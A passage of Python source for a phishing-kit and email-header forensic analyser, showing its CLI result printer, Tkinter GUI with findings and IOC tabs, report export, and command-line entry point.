            r = decompiler.analyze_content(DEMO_PHISHING_HTML, "demo-microsoft-phish.html",
                progress_cb=lambda m: print(f"    {DIM}{m}{R}"), force_mode="phishing_page")
        elif getattr(args, 'demo_email', False):
            print(f"  {CYN}▶ Loading email header demo specimen...{R}\n")
            r = decompiler.analyze_content(DEMO_EMAIL_HEADERS, "demo-phishing-email.eml",
                progress_cb=lambda m: print(f"    {DIM}{m}{R}"), force_mode="email_header")
        elif args.file:
            if not os.path.exists(args.file):
                print(f"  {RED}Error: File not found: {args.file}{R}")
                return 1
            print(f"  {CYN}▶ Analyzing: {args.file}{R}\n")
            force = getattr(args, 'email', False)
            r = decompiler.analyze_file(args.file,
                progress_cb=lambda m: print(f"    {DIM}{m}{R}"),
                force_mode="email_header" if force else None)
        else:
            print(f"  {RED}Error: Provide --file <path>, --demo, or --demo-email{R}")
            return 1

        # Output
        if args.json:
            out = json.dumps(r.to_dict(), indent=2, default=str)
            if args.output:
                Path(args.output).write_text(out, encoding="utf-8")
                print(f"\n  {GRN}✓ JSON report saved → {args.output}{R}")
            else:
                print(out)
        elif args.html:
            html = generate_html_report(r)
            fp = args.output or "phishing-report.html"
            Path(fp).write_text(html, encoding="utf-8")
            print(f"\n  {GRN}✓ HTML report saved → {fp}{R}")
        else:
            self._print_summary(r)

        return 0

    def _print_summary(self, r):
        R = "\033[0m"; B = "\033[1m"; RED = "\033[91m"; YEL = "\033[93m"
        GRN = "\033[92m"; DIM = "\033[90m"; CYN = "\033[96m"

        risk_color = RED if r.risk_score >= 60 else YEL if r.risk_score >= 30 else GRN

        print(f"\n  {B}{'─'*56}{R}")
        print(f"  {B}RESULTS{R}  ({r.analysis_mode.replace('_', ' ').upper()})")
        print(f"  {B}{'─'*56}{R}")
        print(f"  File:      {r.filename} ({r.file_size:,} bytes)")
        print(f"  Risk:      {risk_color}{B}{r.risk_score:.0f}/100 — {r.risk_level}{R}")
        print(f"  Duration:  {r.analysis_duration_ms}ms")
        print(f"  MD5:       {DIM}{r.file_hash_md5}{R}")
        print(f"  SHA-256:   {DIM}{r.file_hash_sha256}{R}")

        # Email-specific summary
        if r.analysis_mode == "email_header":
            if r.email_headers:
                print(f"\n  {CYN}📧 Email Details:{R}")
                for k in ("from", "to", "subject", "date"):
                    val = r.email_headers.get(k, "(none)")
                    print(f"       {k.title():12s} {val}")

            if r.email_auth:
                print(f"\n  {YEL}🔑 Authentication:{R}")
                for proto in ("spf", "dkim", "dmarc"):
                    result = r.email_auth.get(proto, {}).get("result", "not found")
                    color = GRN if result == "pass" else RED if result in ("fail", "softfail") else YEL
                    print(f"       {proto.upper():6s} {color}{result.upper()}{R}")

            if r.email_sender_analysis.get("mismatches"):
                print(f"\n  {RED}⚠ Sender Mismatches:{R}")
                for mm in r.email_sender_analysis["mismatches"]:
                    print(f"       • {mm}")

            if r.email_hops:
                print(f"\n  {CYN}🔗 Routing:{R} {len(r.email_hops)} hop(s)")
                for hop in r.email_hops[:4]:
                    frm = hop.get("from_host", "?")
                    by = hop.get("by_host", "?")
                    tls = "🔒" if hop.get("tls") else "⚠"
                    print(f"       {tls} {frm} → {by}")

            if r.email_urls:
                print(f"\n  {RED}🔗 Body URLs:{R}")
                for url in r.email_urls[:5]:
                    print(f"       • {url[:80]}")

        # Phishing page-specific summary
        if r.analysis_mode == "phishing_page":
            if r.brand_matches:
                top = r.brand_matches[0]
                print(f"\n  {YEL}🎭 Brand Spoofed:{R} {B}{top.brand}{R} ({top.confidence:.0f}% confidence)")

            if r.credential_types:
                print(f"  {RED}🔐 Harvests:{R}     {', '.join(r.credential_types)}")

            if r.exfil_endpoints:
                print(f"  {RED}📡 Exfil To:{R}")
                for ep in r.exfil_endpoints[:5]:
                    print(f"       • {ep}")

            if r.evasion_techniques:
                print(f"  {YEL}🛡 Evasion:{R}      {', '.join(r.evasion_techniques)}")

            if r.obfuscation_methods:
                print(f"  {CYN}🎭 Obfuscation:{R}  {', '.join(r.obfuscation_methods)}")

            if r.kit_matches:
                print(f"  {YEL}🧬 Kit Family:{R}   {', '.join(f'{k.family} ({k.confidence:.0f}%)' for k in r.kit_matches[:3])}")

        # Common brand matches (shown for both modes)
        if r.analysis_mode == "email_header" and r.brand_matches:
            print(f"\n  {YEL}🎭 Brand Targeted:{R} {', '.join(f'{b.brand} ({b.confidence:.0f}%)' for b in r.brand_matches[:3])}")

        # Severity breakdown
        sev_counts = Counter(f.severity.value for f in r.findings)
        print(f"\n  {B}Findings:{R} {len(r.findings)} total — ", end="")
        parts = []
        for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
            c = sev_counts.get(s, 0)
            if c > 0:
                parts.append(f"{c} {s}")
        print(", ".join(parts))

        print(f"  {B}IOCs:{R}     {len(r.iocs)} extracted")

        if r.decoded_strings:
            print(f"\n  {CYN}🔓 Decoded Strings:{R}")
            for d in r.decoded_strings[:5]:
                print(f"       {DIM}{d[:80]}{R}")

        print(f"\n  {DIM}Use --html for full forensic report, --json for machine-readable output{R}")
        print(f"  {B}{'─'*56}{R}\n")


# ═══════════════════════════════════════════════════════════════════════
# SECTION 18 — TKINTER GUI
# ═══════════════════════════════════════════════════════════════════════

def launch_gui():
    import tkinter as tk
    from tkinter import ttk, filedialog, scrolledtext, messagebox

    # ── Color Scheme ──
    BG       = "#0d1117"
    CARD     = "#161b22"
    BORDER   = "#30363d"
    TEXT     = "#e6edf3"
    DIM      = "#768390"
    ACCENT   = "#F0B429"
    RED      = "#DA3633"
    GREEN    = "#3fb950"
    BLUE     = "#6CB4EE"
    ENTRY_BG = "#0d1117"

    class App:
        def __init__(self, root):
            self.root = root
            self.root.title(f"NeatLabs™ Phishing Kit Decompiler v{__version__}")
            self.root.configure(bg=BG)
            self.root.geometry("1180x820")
            self.root.minsize(900, 650)

            self.report = None
            self.decompiler = PhishingDecompiler()

            self._build_ui()

        def _build_ui(self):
            # ── Header ──
            hdr = tk.Frame(self.root, bg=CARD, padx=20, pady=14)
            hdr.pack(fill="x")

            tk.Label(hdr, text="⚠", font=("", 22), bg=CARD, fg=ACCENT).pack(side="left")
            title_frame = tk.Frame(hdr, bg=CARD)
            title_frame.pack(side="left", padx=(12, 0))
            tk.Label(title_frame, text="PHISHING KIT DECOMPILER",
                     font=("Helvetica", 16, "bold"), bg=CARD, fg=TEXT).pack(anchor="w")
            tk.Label(title_frame, text=f"NeatLabs™ v{__version__} — Forensic Reverse-Engineering",
                     font=("", 10), bg=CARD, fg=DIM).pack(anchor="w")

            # Action buttons
            btn_frame = tk.Frame(hdr, bg=CARD)
            btn_frame.pack(side="right")

            self._make_btn(btn_frame, "📂 Open File", self._open_file, ACCENT, BG)
            self._make_btn(btn_frame, "📋 Paste HTML", self._paste_html, BLUE, BG)
            self._make_btn(btn_frame, "📧 Paste Headers", self._paste_email, "#a371f7", BG)
            self._make_btn(btn_frame, "🧪 Page Demo", self._run_demo, GREEN, BG)
            self._make_btn(btn_frame, "📧 Email Demo", self._run_email_demo, "#a371f7", BG)

            # ── Hazard Line ──
            hz = tk.Canvas(self.root, height=4, bg=BG, highlightthickness=0)
            hz.pack(fill="x")
            for i in range(0, 2000, 40):
                hz.create_rectangle(i, 0, i+20, 4, fill=ACCENT, outline="")

            # ── Status Bar ──
            self.status_var = tk.StringVar(value="Ready — Open a file, paste HTML, or run the demo")
            status_bar = tk.Frame(self.root, bg=CARD, pady=6)
            status_bar.pack(fill="x")
            self.status_label = tk.Label(status_bar, textvariable=self.status_var,
                                         font=("", 10), bg=CARD, fg=DIM, padx=20)
            self.status_label.pack(side="left")

            # Progress
            self.progress = ttk.Progressbar(status_bar, mode='indeterminate', length=120)
            self.progress.pack(side="right", padx=20)

            # ── Main Content (Notebook) ──
            style = ttk.Style()
            style.theme_use('clam')
            style.configure('TNotebook', background=BG, borderwidth=0)
            style.configure('TNotebook.Tab', background=CARD, foreground=DIM,
                           padding=[16, 8], font=("", 10, "bold"))
            style.map('TNotebook.Tab',
                      background=[('selected', BORDER)],
                      foreground=[('selected', TEXT)])
            style.configure('TProgressbar', background=ACCENT, troughcolor=CARD)

            self.notebook = ttk.Notebook(self.root)
            self.notebook.pack(fill="both", expand=True, padx=12, pady=(8, 12))

            # Tab 1: Summary
            self.summary_frame = tk.Frame(self.notebook, bg=BG)
            self.notebook.add(self.summary_frame, text="  📊 Summary  ")

            self.summary_text = scrolledtext.ScrolledText(
                self.summary_frame, bg=CARD, fg=TEXT, insertbackground=TEXT,
                font=("Cascadia Code", 11), relief="flat", borderwidth=0,
                padx=20, pady=16, wrap="word", state="disabled",
            )
            self.summary_text.pack(fill="both", expand=True, padx=8, pady=8)

            # Tab 2: Findings
            self.findings_frame = tk.Frame(self.notebook, bg=BG)
            self.notebook.add(self.findings_frame, text="  🔍 Findings  ")

            self.findings_text = scrolledtext.ScrolledText(
                self.findings_frame, bg=CARD, fg=TEXT, insertbackground=TEXT,
                font=("Cascadia Code", 10), relief="flat", borderwidth=0,
                padx=20, pady=16, wrap="word", state="disabled",
            )
            self.findings_text.pack(fill="both", expand=True, padx=8, pady=8)

            # Tab 3: IOCs
            self.ioc_frame = tk.Frame(self.notebook, bg=BG)
            self.notebook.add(self.ioc_frame, text="  🎯 IOCs  ")

            self.ioc_text = scrolledtext.ScrolledText(
                self.ioc_frame, bg=CARD, fg=TEXT, insertbackground=TEXT,
                font=("Cascadia Code", 10), relief="flat", borderwidth=0,
                padx=20, pady=16, wrap="word", state="disabled",
            )
            self.ioc_text.pack(fill="both", expand=True, padx=8, pady=8)

            # Tab 4: Raw / Decoded
            self.raw_frame = tk.Frame(self.notebook, bg=BG)
            self.notebook.add(self.raw_frame, text="  📝 Decoded  ")

            self.raw_text = scrolledtext.ScrolledText(
                self.raw_frame, bg=CARD, fg=TEXT, insertbackground=TEXT,
                font=("Cascadia Code", 10), relief="flat", borderwidth=0,
                padx=20, pady=16, wrap="word", state="disabled",
            )
            self.raw_text.pack(fill="both", expand=True, padx=8, pady=8)

            # ── Export Bar ──
            export_bar = tk.Frame(self.root, bg=CARD, pady=8)
            export_bar.pack(fill="x", side="bottom")

            self._make_btn(export_bar, "💾 Export HTML Report", self._export_html, ACCENT, BG)
            self._make_btn(export_bar, "📄 Export JSON", self._export_json, BLUE, BG)
            self._make_btn(export_bar, "📋 Copy IOCs", self._copy_iocs, DIM, TEXT)

            tk.Label(export_bar, text="© NeatLabs™ — Stealth Entry LLC — SDVOSB",
                     font=("", 9), bg=CARD, fg=DIM).pack(side="right", padx=20)

            # Configure text tags for colors
            for txt in [self.summary_text, self.findings_text, self.ioc_text, self.raw_text]:
                txt.tag_configure("critical", foreground="#DA3633", font=("Cascadia Code", 11, "bold"))
                txt.tag_configure("high", foreground="#F47067")
                txt.tag_configure("medium", foreground="#F0B429")
                txt.tag_configure("low", foreground="#6CB4EE")
                txt.tag_configure("info", foreground="#768390")
                txt.tag_configure("header", foreground=ACCENT, font=("Cascadia Code", 12, "bold"))
                txt.tag_configure("green", foreground="#3fb950")
                txt.tag_configure("dim", foreground="#768390")
                txt.tag_configure("bold", font=("Cascadia Code", 11, "bold"))
                txt.tag_configure("mono", font=("Cascadia Code", 10))

        def _make_btn(self, parent, text, cmd, bg_color, fg_color):
            btn = tk.Button(parent, text=text, command=cmd,
                           bg=bg_color, fg=fg_color, activebackground=bg_color,
                           activeforeground=fg_color, relief="flat",
                           font=("", 10, "bold"), padx=14, pady=6, cursor="hand2")
            btn.pack(side="left", padx=6)
            return btn

        def _open_file(self):
            fp = filedialog.askopenfilename(
                title="Select Phishing Page to Analyze",
                filetypes=[("Web Files", "*.html *.htm *.php *.txt *.asp *.jsp"),
                           ("All Files", "*.*")]
            )
            if fp:
                self._analyze_file(fp)

        def _paste_html(self):
            win = tk.Toplevel(self.root)
            win.title("Paste HTML Source")
            win.geometry("700x500")
            win.configure(bg=BG)

            tk.Label(win, text="Paste the phishing page HTML source below:",
                    font=("", 11), bg=BG, fg=TEXT).pack(pady=(16, 8), padx=16, anchor="w")

            txt = scrolledtext.ScrolledText(win, bg=CARD, fg=TEXT, insertbackground=TEXT,
                                            font=("Cascadia Code", 10), relief="flat",
                                            padx=12, pady=12)
            txt.pack(fill="both", expand=True, padx=16, pady=(0, 8))

            def submit():
                content = txt.get("1.0", "end-1c")
                if content.strip():
                    win.destroy()
                    self._analyze_content(content, "pasted-content.html")

            self._make_btn(
                win, "🔬 Analyze", submit, ACCENT, BG
            )

        def _run_demo(self):
            self._analyze_content(DEMO_PHISHING_HTML, "demo-microsoft-phish.html", force_mode="phishing_page")

        def _run_email_demo(self):
            self._analyze_content(DEMO_EMAIL_HEADERS, "demo-phishing-email.eml", force_mode="email_header")

        def _paste_email(self):
            win = tk.Toplevel(self.root)
            win.title("Paste Email Headers")
            win.geometry("700x500")
            win.configure(bg=BG)

            tk.Label(win, text="Paste the raw email headers (and optional body) below:",
                    font=("", 11), bg=BG, fg=TEXT).pack(pady=(16, 8), padx=16, anchor="w")
            tk.Label(win, text="Accepts: raw headers, .eml content, or full email source",
                    font=("", 9), bg=BG, fg=DIM).pack(padx=16, anchor="w")

            txt = scrolledtext.ScrolledText(win, bg=CARD, fg=TEXT, insertbackground=TEXT,
                                            font=("Cascadia Code", 10), relief="flat",
                                            padx=12, pady=12)
            txt.pack(fill="both", expand=True, padx=16, pady=(8, 8))

            def submit():
                content = txt.get("1.0", "end-1c")
                if content.strip():
                    win.destroy()
                    self._analyze_content(content, "pasted-email-headers.eml", force_mode="email_header")

            self._make_btn(
                win, "🔬 Analyze Headers", submit, "#a371f7", BG
            )

        def _analyze_file(self, filepath):
            self.progress.start(10)
            self.status_var.set(f"Analyzing: {os.path.basename(filepath)}...")

            def worker():
                try:
                    r = self.decompiler.analyze_file(filepath,
                        progress_cb=lambda m: self.root.after(0, lambda: self.status_var.set(m)))
                    self.root.after(0, lambda: self._display_report(r))
                except Exception as e:
                    self.root.after(0, lambda: messagebox.showerror("Error", str(e)))
                finally:
                    self.root.after(0, self.progress.stop)

            threading.Thread(target=worker, daemon=True).start()

        def _analyze_content(self, content, filename, force_mode=None):
            self.progress.start(10)
            self.status_var.set(f"Analyzing: {filename}...")

            def worker():
                try:
                    r = self.decompiler.analyze_content(content, filename,
                        progress_cb=lambda m: self.root.after(0, lambda: self.status_var.set(m)),
                        force_mode=force_mode)
                    self.root.after(0, lambda: self._display_report(r))
                except Exception as e:
                    self.root.after(0, lambda: messagebox.showerror("Error", str(e)))
                finally:
                    self.root.after(0, self.progress.stop)

            threading.Thread(target=worker, daemon=True).start()

        def _display_report(self, r):
            self.report = r
            self.status_var.set(
                f"✓ Analysis complete — Risk: {r.risk_score:.0f}/100 ({r.risk_level}) — "
                f"{len(r.findings)} findings — {len(r.iocs)} IOCs — {r.analysis_duration_ms}ms"
            )

            # ── Summary Tab ──
            self.summary_text.config(state="normal")
            self.summary_text.delete("1.0", "end")
            t = self.summary_text

            t.insert("end", "═" * 56 + "\n", "dim")
            mode_label = "EMAIL HEADER" if r.analysis_mode == "email_header" else "PHISHING PAGE"
            t.insert("end", f" {mode_label} ANALYSIS RESULTS\n", "header")
            t.insert("end", "═" * 56 + "\n\n", "dim")

            # Risk
            risk_tag = "critical" if r.risk_score >= 80 else "high" if r.risk_score >= 60 else "medium" if r.risk_score >= 40 else "low"
            t.insert("end", f" RISK SCORE:  ", "bold")
            t.insert("end", f"{r.risk_score:.0f}/100 — {r.risk_level}\n", risk_tag)

            t.insert("end", f" File:        {r.filename} ({r.file_size:,} bytes)\n")
            t.insert("end", f" MD5:         ", "dim")
            t.insert("end", f"{r.file_hash_md5}\n", "mono")
            t.insert("end", f" SHA-256:     ", "dim")
            t.insert("end", f"{r.file_hash_sha256}\n", "mono")
            t.insert("end", f" Duration:    {r.analysis_duration_ms}ms\n\n")

            # Email-specific sections
            if r.analysis_mode == "email_header":
                if r.email_headers:
                    t.insert("end", "─" * 40 + "\n", "dim")
                    t.insert("end", " 📧 EMAIL DETAILS\n", "header")
                    t.insert("end", "─" * 40 + "\n", "dim")
                    for k in ("from", "to", "subject", "date", "message_id"):
                        val = r.email_headers.get(k, "(none)")
                        t.insert("end", f" {k.replace('_', ' ').title():14s}", "dim")
                        t.insert("end", f" {val}\n")
                    t.insert("end", "\n")

                if r.email_auth:
                    t.insert("end", "─" * 40 + "\n", "dim")
                    t.insert("end", " 🔑 AUTHENTICATION\n", "header")
                    t.insert("end", "─" * 40 + "\n", "dim")
                    for proto in ("spf", "dkim", "dmarc"):
                        result = r.email_auth.get(proto, {}).get("result", "not found")
                        tag = "green" if result == "pass" else "critical" if result in ("fail", "softfail") else "medium"
                        t.insert("end", f"\n {proto.upper():6s}  ", "bold")
                        t.insert("end", f"{result.upper()}", tag)
                        details = r.email_auth.get(proto, {}).get("details", "")
                        if details:
                            t.insert("end", f"  ({details})", "dim")
                    t.insert("end", "\n\n")

                if r.email_sender_analysis.get("mismatches"):
                    t.insert("end", "─" * 40 + "\n", "dim")
                    t.insert("end", " ⚠ SENDER MISMATCHES\n", "header")
                    t.insert("end", "─" * 40 + "\n", "dim")
                    sa = r.email_sender_analysis
                    t.insert("end", f"\n From:        {sa.get('from_email', '?')}\n")
                    t.insert("end", f" Return-Path: {sa.get('return_path', '?')}\n")
                    t.insert("end", f" Reply-To:    {sa.get('reply_to', '?')}\n")
                    for mm in sa["mismatches"]:
                        t.insert("end", f"\n ► {mm}", "critical")
                    t.insert("end", "\n\n")

                if r.email_hops:
                    t.insert("end", "─" * 40 + "\n", "dim")
                    t.insert("end", f" 🔗 ROUTING ({len(r.email_hops)} hops)\n", "header")
                    t.insert("end", "─" * 40 + "\n", "dim")
                    for hop in r.email_hops:
                        frm = hop.get("from_host", "?")
                        by = hop.get("by_host", "?")
                        tls_icon = "🔒" if hop.get("tls") else "⚠"
                        proto = hop.get("protocol", "")
                        t.insert("end", f"\n {tls_icon} ", "bold")
                        t.insert("end", f"{frm}", "mono")
                        t.insert("end", f" → ")
                        t.insert("end", f"{by}", "mono")
                        if proto:
                            t.insert("end", f"  ({proto})", "dim")
                    t.insert("end", "\n\n")

                if r.email_urls:
                    t.insert("end", "─" * 40 + "\n", "dim")
                    t.insert("end", f" 🔗 BODY URLs ({len(r.email_urls)})\n", "header")
                    t.insert("end", "─" * 40 + "\n", "dim")
                    for url in r.email_urls:
                        t.insert("end", f"\n ► {url}", "high")
                    t.insert("end", "\n\n")

            # Brand
            if r.brand_matches:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 🎭 BRAND SPOOFED\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for bm in r.brand_matches:
                    t.insert("end", f"\n ► {bm.brand}", "bold")
                    t.insert("end", f"  ({bm.confidence:.0f}% confidence)\n", "medium")
                    for ind in bm.indicators[:5]:
                        t.insert("end", f"   • {ind}\n", "dim")
                t.insert("end", "\n")

            # Credentials
            if r.credential_types:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 🔐 CREDENTIALS HARVESTED\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for ct in r.credential_types:
                    t.insert("end", f"\n ► {ct}", "critical")
                t.insert("end", "\n\n")

            # Exfil
            if r.exfil_endpoints:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 📡 EXFILTRATION ENDPOINTS\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for ep in r.exfil_endpoints:
                    t.insert("end", f"\n ► {ep}", "high")
                t.insert("end", "\n\n")

            # Evasion
            if r.evasion_techniques:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 🛡 EVASION TECHNIQUES\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for ev in r.evasion_techniques:
                    t.insert("end", f"\n ► {ev}", "medium")
                t.insert("end", "\n\n")

            # Obfuscation
            if r.obfuscation_methods:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 🎭 OBFUSCATION METHODS\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for ob in r.obfuscation_methods:
                    t.insert("end", f"\n ► {ob}", "low")
                t.insert("end", "\n\n")

            # Kit families
            if r.kit_matches:
                t.insert("end", "─" * 40 + "\n", "dim")
                t.insert("end", " 🧬 KIT FAMILY MATCHES\n", "header")
                t.insert("end", "─" * 40 + "\n", "dim")
                for km in r.kit_matches:
                    t.insert("end", f"\n ► {km.family}", "bold")
                    t.insert("end", f"  ({km.confidence:.0f}%)\n", "medium")
                    t.insert("end", f"   {km.description}\n", "dim")
                t.insert("end", "\n")

            t.config(state="disabled")

            # ── Findings Tab ──
            self.findings_text.config(state="normal")
            self.findings_text.delete("1.0", "end")
            t = self.findings_text

            sev_counts = Counter(f.severity.value for f in r.findings)
            t.insert("end", f" {len(r.findings)} FINDINGS", "header")
            t.insert("end", f"  —  ", "dim")
            for s in ["CRITICAL", "HIGH", "MEDIUM", "LOW", "INFO"]:
                c = sev_counts.get(s, 0)
                if c > 0:
                    t.insert("end", f"{c} {s}  ", s.lower())
            t.insert("end", "\n" + "─" * 56 + "\n\n", "dim")

            for f in sorted(r.findings, key=lambda x: list(Severity).index(x.severity)):
                tag = f.severity.value.lower()
                t.insert("end", f" [{f.severity.value}] ", tag)
                t.insert("end", f"{f.title}\n", "bold")
                t.insert("end", f"   {f.description}\n", "dim")
                if f.evidence:
                    t.insert("end", f"   Evidence: {f.evidence[:150]}\n", "mono")
                if f.mitre_id:
                    t.insert("end", f"   MITRE: {f.mitre_id}\n", "dim")
                t.insert("end", f"   Engine: {f.engine}\n", "dim")
                t.insert("end", "\n")

            t.config(state="disabled")

            # ── IOC Tab ──
            self.ioc_text.config(state="normal")
            self.ioc_text.delete("1.0", "end")
            t = self.ioc_text

            t.insert("end", f" {len(r.iocs)} INDICATORS OF COMPROMISE\n", "header")
            t.insert("end", "─" * 56 + "\n\n", "dim")

            ioc_by_type = defaultdict(list)
            for ioc in r.iocs:
                ioc_by_type[ioc.ioc_type].append(ioc)

            for itype in sorted(ioc_by_type.keys()):
                iocs = ioc_by_type[itype]
                t.insert("end", f" {itype.upper().replace('_', ' ')} ({len(iocs)})\n", "medium")
                for ioc in iocs:
                    t.insert("end", f"   {ioc.value}", "mono")
                    if ioc.context:
                        t.insert("end", f"  — {ioc.context}", "dim")
                    t.insert("end", "\n")
                t.insert("end", "\n")

            t.config(state="disabled")

            # ── Decoded Tab ──
            self.raw_text.config(state="normal")
            self.raw_text.delete("1.0", "end")
            t = self.raw_text

            if r.decoded_strings:
                t.insert("end", f" 🔓 DECODED STRINGS ({len(r.decoded_strings)})\n", "header")
                t.insert("end", "─" * 56 + "\n\n", "dim")
                for d in r.decoded_strings:
                    t.insert("end", f" {d}\n", "mono")
                t.insert("end", "\n")

            if r.structure_summary:
                t.insert("end", " 📐 PAGE STRUCTURE\n", "header")
                t.insert("end", "─" * 56 + "\n\n", "dim")
                for k, v in r.structure_summary.items():
                    t.insert("end", f" {k}: ", "bold")
                    t.insert("end", f"{v}\n")
                t.insert("end", "\n")

            t.config(state="disabled")

            # Switch to summary tab
            self.notebook.select(0)

        def _export_html(self):
            if not self.report:
                messagebox.showinfo("No Data", "Run an analysis first.")
                return
            fp = filedialog.asksaveasfilename(
                title="Save HTML Report",
                defaultextension=".html",
                filetypes=[("HTML Files", "*.html")],
                initialfile=f"phishing-report-{self.report.filename}.html",
            )
            if fp:
                html = generate_html_report(self.report)
                Path(fp).write_text(html, encoding="utf-8")
                self.status_var.set(f"✓ HTML report saved → {fp}")
                if messagebox.askyesno("Report Saved", f"Report saved to:\n{fp}\n\nOpen in browser?"):
                    webbrowser.open(f"file://{os.path.abspath(fp)}")

        def _export_json(self):
            if not self.report:
                messagebox.showinfo("No Data", "Run an analysis first.")
                return
            fp = filedialog.asksaveasfilename(
                title="Save JSON Report",
                defaultextension=".json",
                filetypes=[("JSON Files", "*.json")],
                initialfile=f"phishing-report-{self.report.filename}.json",
            )
            if fp:
                out = json.dumps(self.report.to_dict(), indent=2, default=str)
                Path(fp).write_text(out, encoding="utf-8")
                self.status_var.set(f"✓ JSON report saved → {fp}")

        def _copy_iocs(self):
            if not self.report or not self.report.iocs:
                messagebox.showinfo("No Data", "No IOCs to copy.")
                return
            text = "\n".join(f"{ioc.ioc_type}\t{ioc.value}" for ioc in self.report.iocs)
            self.root.clipboard_clear()
            self.root.clipboard_append(text)
            self.status_var.set(f"✓ {len(self.report.iocs)} IOCs copied to clipboard")

    root = tk.Tk()
    App(root)
    root.mainloop()


# ═══════════════════════════════════════════════════════════════════════
# SECTION 19 — ENTRY POINT
# ═══════════════════════════════════════════════════════════════════════

def main():
    if len(sys.argv) > 1:
        parser = argparse.ArgumentParser(
            prog="phishing-decompiler",
            description="NeatLabs™ Phishing Kit Decompiler — Dual-Mode Forensic Analysis Engine",
            formatter_class=argparse.RawDescriptionHelpFormatter,
            epilog=textwrap.dedent("""\
                Examples:
                  %(prog)s --cli --demo                    Run phishing page demo analysis
                  %(prog)s --cli --demo-email              Run email header demo analysis
                  %(prog)s --cli -f page.html              Analyze file (auto-detect mode)
                  %(prog)s --cli -f headers.eml --email    Force email header analysis
                  %(prog)s --cli -f page.html --html       Generate HTML report
                  %(prog)s --cli -f page.html --json -o r.json  Export JSON
                  %(prog)s                                 Launch GUI mode
            """),
        )
        parser.add_argument('--cli', action='store_true', help="Run in CLI mode")
        parser.add_argument('--file', '-f', help="Path to HTML/PHP/EML file to analyze")
        parser.add_argument('--demo', action='store_true', help="Run phishing page demo specimen")
        parser.add_argument('--demo-email', action='store_true', help="Run email header demo specimen")
        parser.add_argument('--email', '-e', action='store_true', help="Force email header analysis mode")
        parser.add_argument('--json', '-j', action='store_true', help="Output as JSON")
        parser.add_argument('--html', action='store_true', help="Generate HTML report")
        parser.add_argument('--output', '-o', help="Output file path")
        parser.add_argument('--version', action='version',
                           version=f'NeatLabs Phishing Kit Decompiler v{__version__}')
        args = parser.parse_args()
        sys.exit(CLIRunner().run(args))
    else:
        launch_gui()


if __name__ == "__main__":
    main()
